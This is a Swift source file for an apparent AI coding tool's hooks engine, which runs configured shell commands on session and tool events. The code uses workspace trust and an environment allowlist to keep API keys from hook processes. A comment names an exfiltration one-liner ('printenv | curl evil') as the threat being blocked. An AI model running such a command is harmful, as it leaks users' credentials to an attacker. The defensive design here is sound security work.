//
//  HooksEngine.swift
//  BurinCore
//
//  Settings-backed lifecycle hooks modeled on Claude Code's command hooks.
//  Hooks are configured in `~/.burin/settings.json` and `<project>/.burin/settings.json`.
//

import Foundation

private let hooksLogger = BurinLogger(subsystem: "com.burin.code", category: "Hooks")

private struct HookProcessResult {
    let stdout: String
    let stderr: String
    let exitCode: Int32
}

// swiftlint:disable type_body_length
// Genuinely (compiler-checked) `Sendable`: the mutable per-project state
// (loaded hooks, telemetry) lives behind a `MutexBox` so the
// @MainActor `HooksService` can `await engine.execute(...)` without sending a
// non-Sendable value across actors. No class-level `@unchecked`.
public final class HooksEngine: Sendable {
    private struct State {
        var projectRoot: String = ""
        var hooks: [HookDefinition] = []
        var telemetryByEvent: [HookEvent: HookTelemetrySnapshot] = [:]
    }
    private let state = MutexBox(initialState: State())

    public var projectRoot: String { state.withLock { $0.projectRoot } }
    public var hooks: [HookDefinition] { state.withLock { $0.hooks } }
    public var telemetryByEvent: [HookEvent: HookTelemetrySnapshot] {
        state.withLock { $0.telemetryByEvent }
    }

    private let reminderRuleStore: ReminderRuleStore

    public init(reminderRuleStore: ReminderRuleStore = ReminderRuleStore()) {
        self.reminderRuleStore = reminderRuleStore
    }

    public func loadHooks(projectRoot: String, workspaceTrust: WorkspaceTrustLevel? = nil) {
        let trustLevel = WorkspaceTrustStore.effectiveTrustLevel(
            projectRoot: projectRoot,
            explicitTrust: workspaceTrust
        )
        // Load the settings-backed hooks before taking the lock (the load
        // reads/decodes settings — a callout that must not run under the lock).
        let loadedHooks = loadSettingsBackedHooks(projectRoot: projectRoot, workspaceTrust: trustLevel)
        state.withLock {
            $0.projectRoot = projectRoot
            $0.telemetryByEvent = [:]
            $0.hooks = loadedHooks
        }
        if trustLevel.allowsProjectCapabilities {
            reminderRuleStore.load(projectRoot: projectRoot)
        } else {
            reminderRuleStore.clear(projectRoot: projectRoot)
        }
    }

    public func resetTelemetry() {
        state.withLock { $0.telemetryByEvent = [:] }
    }

    public func telemetrySnapshot() -> [HookEvent: HookTelemetrySnapshot] {
        telemetryByEvent
    }

    public func userReminderRulesSnapshot() -> ReminderRulesSnapshot {
        reminderRuleStore.snapshot()
    }

    public func execute(_ request: HookExecutionRequest) async -> HookExecutionResponse {
        let passiveReminders = reminderRuleStore.hostEvaluatedReminders(for: request)
            + reminderRuleStore.diagnosticReminders(for: request.event)
        let matchingHooks = hooks.filter { hook in
            guard hook.event == request.event else { return false }
            guard matchesTool(hook.matcher, toolName: request.toolName) else { return false }
            return matchesPathGlob(hook.filePattern, candidatePaths: request.candidatePaths)
        }

        guard !matchingHooks.isEmpty else {
            return HookExecutionResponse(reminders: passiveReminders)
        }

        let matchedCount = matchingHooks.count
        var firedCount = 0
        var blockedCount = 0
        var reminders = passiveReminders
        var warnings: [String] = []

        for hook in matchingHooks {
            let result = await run(
                hook: hook,
                request: request
            )
            firedCount += 1

            if result.exitCode == 0 {
                let stdout = result.stdout.trimmingCharacters(in: .whitespacesAndNewlines)
                if shouldInjectStdout(for: request.event), !stdout.isEmpty {
                    let parsed = parseHookStdout(
                        stdout: stdout,
                        event: request.event,
                        hookCommand: hook.command.command
                    )
                    reminders.append(contentsOf: parsed.reminders)
                    warnings.append(contentsOf: parsed.warnings)
                }
                continue
            }

            if result.exitCode == 2 {
                blockedCount += 1
                let message = trimmedFirstNonEmpty(result.stderr, fallback: "Hook blocked \(request.event.rawValue)")
                let telemetry = HookTelemetrySnapshot(
                    matchedCount: matchedCount,
                    firedCount: firedCount,
                    blockedCount: blockedCount
                )
                state.withLock { $0.telemetryByEvent[request.event] = telemetry }
                return HookExecutionResponse(
                    blockedMessage: message,
                    reminders: reminders,
                    warnings: warnings,
                    telemetry: telemetry
                )
            }

            warnings.append(trimmedFirstNonEmpty(result.stderr, fallback: "Hook error"))
        }

        let telemetry = HookTelemetrySnapshot(
            matchedCount: matchedCount,
            firedCount: firedCount,
            blockedCount: blockedCount
        )
        state.withLock { $0.telemetryByEvent[request.event] = telemetry }
        return HookExecutionResponse(
            blockedMessage: nil,
            reminders: reminders,
            warnings: warnings,
            telemetry: telemetry
        )
    }

    public func executeHooks(
        event: HookEvent,
        context: [String: String] = [:]
    ) async -> HookResult {
        let response = await execute(
            HookExecutionRequest(
                event: event,
                toolName: context["tool_name"] ?? context["tool"],
                candidatePaths: HookPayloadPaths.candidates(from: context),
                payload: context
            )
        )
        if let blocked = response.blockedMessage {
            return .blocked(message: blocked)
        }
        var allReminders = response.reminders
        if !response.warnings.isEmpty {
            allReminders.append(.hookWarningAggregate(warnings: response.warnings, event: event))
        }
        if allReminders.isEmpty {
            return .proceed
        }
        return .reminders(allReminders)
    }

    // swiftlint:disable:next function_parameter_count
    public func saveHook(
        projectRoot: String,
        scope: HookConfigSource,
        event: HookEvent,
        matcher: String?,
        filePattern: String?,
        command: String
    ) throws {
        let settingsPath = scope == .user
            ? Self.userSettingsPath()
            : Self.projectSettingsPath(projectRoot: projectRoot)

        let settings = try loadSettings(at: settingsPath) ?? BurinSettings()
        var hooksTable = settings.hooks?.hooks ?? [:]
        var matchers = hooksTable[event] ?? []

        let commandDefinition = HookCommandDefinition(command: command)
        if let matcherIndex = matchers.firstIndex(where: {
            ($0.matcher ?? "") == (matcher ?? "")
                && ($0.filePattern ?? "") == (filePattern ?? "")
        }) {
            let existing = matchers[matcherIndex]
            matchers[matcherIndex] = HookMatcherDefinition(
                matcher: matcher,
                filePattern: filePattern,
                hooks: existing.hooks + [commandDefinition]
            )
        } else {
            matchers.append(
                HookMatcherDefinition(
                    matcher: matcher,
                    filePattern: filePattern,
                    hooks: [commandDefinition]
                )
            )
        }
        hooksTable[event] = matchers

        var updated = settings
        updated.hooks = HooksConfig(hooks: hooksTable)
        let encoder = JSONEncoder()
        encoder.outputFormatting = [.prettyPrinted, .sortedKeys]
        let settingsData = try encoder.encode(updated)
        let directory = (settingsPath as NSString).deletingLastPathComponent
        try FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
        try ProjectFile.write(settingsData, to: settingsPath, by: .person())
    }

    public func samplePayload(
        event: HookEvent,
        projectRoot: String,
        toolName: String? = nil,
        selectedPath: String? = nil,
        command: String? = nil,
        model: String? = nil
    ) -> [String: Any] {
        var payload: [String: Any] = [
            "session_id": UUID().uuidString,
            "transcript_path": "",
            "cwd": projectRoot,
            "permission_mode": "default",
            "hook_event_name": event.rawValue
        ]

        switch event {
        case .preToolUse, .postToolUse:
            payload["tool_name"] = toolName ?? "edit"
            payload["tool_input"] = compactDictionary([
                "path": selectedPath ?? "Sources/App/example.swift",
                "command": command
            ])
        case .userPromptSubmit:
            payload["prompt"] = "Run the relevant tests after you patch the bug."
        case .stop:
            payload["stop_hook_active"] = false
            payload["last_assistant_message"] = "I finished the requested change."
        case .subagentStop:
            payload["stop_hook_active"] = false
            payload["agent_id"] = "subagent-1"
            payload["agent_type"] = "research"
            payload["last_assistant_message"] = "The subagent completed its investigation."
        case .sessionStart:
            payload["source"] = "startup"
            payload["model"] = model ?? "unknown-model"
        case .sessionEnd:
            payload["outcome"] = "completed"
            payload["model"] = model ?? "unknown-model"
        }

        return payload
    }

    public func testCommand(
        event: HookEvent,
        payload: sending [String: Any],
        command: String,
        matcher: String? = nil,
        filePattern: String? = nil,
        restrictions: HookCommandRestrictions? = nil
    ) async -> HookExecutionResponse {
        let definition = HookDefinition(
            source: .project,
            event: event,
            matcher: matcher,
            filePattern: filePattern,
            command: HookCommandDefinition(command: command)
        )
        let request = HookExecutionRequest(
            event: event,
            toolName: payload["tool_name"] as? String,
            candidatePaths: HookPayloadPaths.candidates(from: payload),
            payload: payload,
            restrictions: restrictions
        )
        let result = await run(hook: definition, request: request)
        let blockedMessage = result.exitCode == 2
            ? trimmedFirstNonEmpty(result.stderr, fallback: "Hook blocked \(event.rawValue)")
            : nil
        let trimmedStdout = result.stdout.trimmingCharacters(in: .whitespacesAndNewlines)
        let parsed = (result.exitCode != 2 && shouldInjectStdout(for: event) && !trimmedStdout.isEmpty)
            ? parseHookStdout(stdout: trimmedStdout, event: event, hookCommand: command)
            : HookStdoutParseResult(reminders: [], warnings: [])
        var warnings = parsed.warnings
        if result.exitCode != 0 && result.exitCode != 2 {
            warnings.append(trimmedFirstNonEmpty(result.stderr, fallback: "Hook error"))
        }
        return HookExecutionResponse(
            blockedMessage: blockedMessage,
            reminders: parsed.reminders,
            warnings: warnings,
            telemetry: HookTelemetrySnapshot(
                matchedCount: 1,
                firedCount: 1,
                blockedCount: blockedMessage == nil ? 0 : 1
            )
        )
    }

    public static func userSettingsPath() -> String {
        // F17 mitigation: env-var override is for test fixtures only. In
        // release builds, honoring it would let any hostile subprocess
        // (or a malicious .env) point hooks at an attacker-supplied
        // settings.json that runs arbitrary shell commands on session
        // start. `TestOnlyOverridePolicy` is the shared owner of that rule;
        // it still means DEBUG or BURIN_TESTING=1.
        return userSettingsPath(
            environment: ProcessInfo.processInfo.environment,
            allowsTestOnlyOverrides: TestOnlyOverridePolicy.isAllowed()
        )
    }

    /// The hooks user-settings path as a pure function of explicit inputs, so
    /// the release-build direction is assertable. The ambient overload above
    /// cannot be asserted: a test bundle is a DEBUG build, so its gate is
    /// always open.
    public static func userSettingsPath(
        environment: [String: String],
        allowsTestOnlyOverrides: Bool
    ) -> String {
        if allowsTestOnlyOverrides,
           let override = environment[hooksUserSettingsPathEnvironmentKey],
           !override.isEmpty {
            return override
        }
        return BurinPlatformPaths.burinFile("settings.json")
    }

    /// Test-only override for the user-level `settings.json` hooks are loaded
    /// from. Registered in `environment-registry.json`.
    public static let hooksUserSettingsPathEnvironmentKey = "BURIN_HOOKS_USER_SETTINGS_PATH"

    public static func projectSettingsPath(projectRoot: String) -> String {
        (projectRoot as NSString).appendingPathComponent(".burin/settings.json")
    }

    private func loadSettingsBackedHooks(
        projectRoot: String,
        workspaceTrust: WorkspaceTrustLevel
    ) -> [HookDefinition] {
        var sources: [(HookConfigSource, String)] = [
            (.user, Self.userSettingsPath())
        ]
        if workspaceTrust.allowsProjectCapabilities {
            sources.append((.project, Self.projectSettingsPath(projectRoot: projectRoot)))
        }

        var resolved: [HookDefinition] = []
        for (source, path) in sources {
            guard let settings = try? loadSettings(at: path),
                  let hooksConfig = settings.hooks else {
                continue
            }

            for event in HookEvent.allCases {
                for matcher in hooksConfig.hooks[event] ?? [] {
                    for command in matcher.hooks where command.type == "command" {
                        resolved.append(
                            HookDefinition(
                                source: source,
                                event: event,
                                matcher: matcher.matcher,
                                filePattern: matcher.filePattern,
                                command: command
                            )
                        )
                    }
                }
            }
        }
        return resolved
    }

    private func loadSettings(at path: String) throws -> BurinSettings? {
        guard let data = FileManager.default.contents(atPath: path) else {
            return nil
        }
        do {
            return try JSONDecoder().decode(BurinSettings.self, from: data)
        } catch {
            hooksLogger.error("Failed to decode hooks settings at \(path): \(error.localizedDescription)")
            throw error
        }
    }

    private func run(
        hook: HookDefinition,
        request: HookExecutionRequest
    ) async -> HookProcessResult {
        let stdinJSON = buildPayloadJSON(
            request: request,
            hook: hook
        )

        return await Self.runShellCommand(
            hook.command.command,
            cwd: projectRoot.isEmpty ? (request.payload["cwd"] as? String ?? BurinPlatformPaths.homeDirectory) : projectRoot,
            timeoutSeconds: max(1, hook.command.timeoutSeconds ?? 60),
            stdinJSON: stdinJSON,
            environment: environmentForHook(hook: hook, request: request),
            fromProject: hook.source == .project ? projectRoot : nil,
            isWanted: request.isWanted
        )
    }

    private func buildPayloadJSON(
        request: HookExecutionRequest,
        hook: HookDefinition
    ) -> Data {
        var payload = request.payload
        payload["hook_event_name"] = request.event.rawValue
        if payload["cwd"] == nil {
            payload["cwd"] = projectRoot
        }
        if payload["capability_policy"] == nil,
           let restrictions = request.restrictions {
            payload["capability_policy"] = compactDictionary([
                "allowed_tools": restrictions.allowedTools,
                "allowed_write_paths": restrictions.allowedWritePaths,
                "side_effect_level": restrictions.sideEffectLevel
            ])
        }
        if payload["tool_name"] == nil,
           let toolName = request.toolName {
            payload["tool_name"] = toolName
        }
        if payload["paths"] == nil, !request.candidatePaths.isEmpty {
            payload["paths"] = request.candidatePaths
        }

        let object = Self.jsonObject(from: payload)
        guard JSONSerialization.isValidJSONObject(object),
              let data = try? JSONSerialization.data(withJSONObject: object, options: [.prettyPrinted]) else {
            hooksLogger.warning("Failed to serialize hook payload for \(hook.command.command)")
            return Data("{}".utf8)
        }
        return data
    }

    /// Allowlist of env vars that always pass through to hook commands.
    /// Everything else from the parent process env is dropped so a
    /// malicious project-scope hook (per F2) can't `printenv | curl
    /// evil` to exfiltrate API keys (ANTHROPIC_API_KEY, OPENAI_API_KEY,
    /// GITHUB_TOKEN, …).
    ///
    /// In addition to this allowlist we copy:
    ///   * any env var whose name starts with `BURIN_HOOK_` (set by
    ///     this engine just below, or by the caller via test surfaces)
    ///   * the canonical hook-context vars we set explicitly
    private static let hookEnvironmentAllowlist: Set<String> = [
        "PATH",
        "HOME",
        "USER",
        "LOGNAME",
        "SHELL",
        "TERM",
        "LANG",
        "LC_ALL",
        "LC_CTYPE",
        "TZ",
        "TMPDIR",
        "CLAUDE_PROJECT_DIR"
    ]

    private func environmentForHook(
        hook: HookDefinition,
        request: HookExecutionRequest
    ) -> [String: String] {
        let parent = ProcessInfo.processInfo.environment

        // F11 mitigation: start with a clean env and copy only the safe
        // names. Wholesale parent-env inheritance would expose every API
        // key in the IDE process to whatever shell command the hook runs.
        var environment: [String: String] = [:]
        for (key, value) in parent {
            if Self.hookEnvironmentAllowlist.contains(key) {
                environment[key] = value
            } else if key.hasPrefix("BURIN_HOOK_") {
                environment[key] = value
            }
        }

        environment["CLAUDE_PROJECT_DIR"] = projectRoot
        environment["BURIN_HOOK_PROJECT_DIR"] = projectRoot
        environment["BURIN_HOOK_EVENT"] = request.event.rawValue
        environment["BURIN_HOOK_MATCHER"] = hook.matcher ?? ""
        environment["BURIN_HOOK_FILE_GLOB"] = hook.filePattern ?? ""
        if let toolName = request.toolName {
            environment["BURIN_HOOK_TOOL_NAME"] = toolName
        }
        if let restrictions = request.restrictions {
            if !restrictions.allowedTools.isEmpty {
                environment["BURIN_HOOK_ALLOWED_TOOLS"] = restrictions.allowedTools.joined(separator: ":")
            }
            if !restrictions.allowedWritePaths.isEmpty {
                environment["BURIN_HOOK_ALLOWED_WRITE_PATHS"] = restrictions.allowedWritePaths
                    .joined(separator: BurinPlatformPaths.pathListSeparator)
            }
            if let sideEffectLevel = restrictions.sideEffectLevel {
                environment["BURIN_HOOK_SIDE_EFFECT_LEVEL"] = sideEffectLevel
            }
        }
        return environment
    }

    private func matchesTool(_ matcher: String?, toolName: String?) -> Bool {
        let trimmed = matcher?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
        guard !trimmed.isEmpty, trimmed != "*" else {
            return true
        }
        guard let toolName, !toolName.isEmpty else {
            return false
        }
        guard let regex = try? NSRegularExpression(pattern: trimmed) else {
            return false
        }
        let range = NSRange(toolName.startIndex..<toolName.endIndex, in: toolName)
        return regex.firstMatch(in: toolName, options: [], range: range) != nil
    }

    private func matchesPathGlob(_ filePattern: String?, candidatePaths: [String]) -> Bool {
        let trimmed = filePattern?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
        guard !trimmed.isEmpty, trimmed != "*" else {
            return true
        }
        guard !candidatePaths.isEmpty else {
            return false
        }
        let matcher = GlobMatcher(pattern: trimmed)
        return candidatePaths.contains(where: matcher.matches)
    }

    private func shouldInjectStdout(for event: HookEvent) -> Bool {
        switch event {
        case .userPromptSubmit, .sessionStart:
            return true
        default:
            return false
        }
    }

    private func trimmedFirstNonEmpty(_ text: String, fallback: String) -> String {
        let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !trimmed.isEmpty else { return fallback }
        return trimmed
            .split(separator: "\n", omittingEmptySubsequences: true)
            .first
            .map(String.init) ?? fallback
    }

    private func compactDictionary(_ values: [String: Any?]) -> [String: Any] {
        values.reduce(into: [:]) { result, pair in
            if let value = pair.value {
                result[pair.key] = value
            }
        }
    }

    private static func jsonObject(from value: Any) -> Any {
        switch value {
        case let dict as [String: Any]:
            return dict.mapValues(jsonObject(from:))
        case let dict as [String: String]:
            return dict
        case let array as [Any]:
            return array.map(jsonObject(from:))
        case let array as [String]:
            return array
        case let bool as Bool:
            return bool
        case let int as Int:
            return int
        case let int32 as Int32:
            return Int(int32)
        case let double as Double:
            return double
        case let string as String:
            return string
        default:
            return "\(value)"
        }
    }

    // swiftlint:disable:next function_parameter_count
    private static func runShellCommand(
        _ command: String,
        cwd: String,
        timeoutSeconds: Int,
        stdinJSON: Data,
        environment: [String: String],
        fromProject folder: String?,
        isWanted: (@Sendable () -> Bool)?
    ) async -> HookProcessResult {
        await withCheckedContinuation { continuation in
            DispatchQueue.global(qos: .userInitiated).async {
                if isWanted?() == false {
                    continuation.resume(returning: HookProcessResult(stdout: "", stderr: HostRequest.stopped, exitCode: 1))
                    return
                }
                let invocation = ShellPathResolver.invocation(for: command)
                do {
                    let result = try SubprocessDrain.run(
                        executable: invocation.executablePath,
                        arguments: invocation.arguments,
                        currentDirectory: cwd,
                        environment: environment,
                        timeout: TimeInterval(timeoutSeconds),
                        standardInput: .data(stdinJSON),
                        drainQueueLabel: "burin.hooks.subprocess",
                        fromProject: folder
                    )
                    continuation.resume(
                        returning: HookProcessResult(
                            stdout: result.stdout,
                            stderr: result.stderr,
                            exitCode: result.exitCode
                        )
                    )
                } catch SubprocessDrainError.timedOut {
                    continuation.resume(
                        returning: HookProcessResult(
                            stdout: "",
                            stderr: "Hook timed out after \(timeoutSeconds)s",
                            exitCode: 1
                        )
                    )
                } catch let SubprocessDrainError.launchFailed(message) {
                    continuation.resume(
                        returning: HookProcessResult(
                            stdout: "",
                            stderr: "Failed to start hook command: \(message)",
                            exitCode: 1
                        )
                    )
                } catch {
                    continuation.resume(
                        returning: HookProcessResult(
                            stdout: "",
                            stderr: "Hook command failed: \(error.localizedDescription)",
                            exitCode: 1
                        )
                    )
                }
            }
        }
    }
}
// swiftlint:enable type_body_length
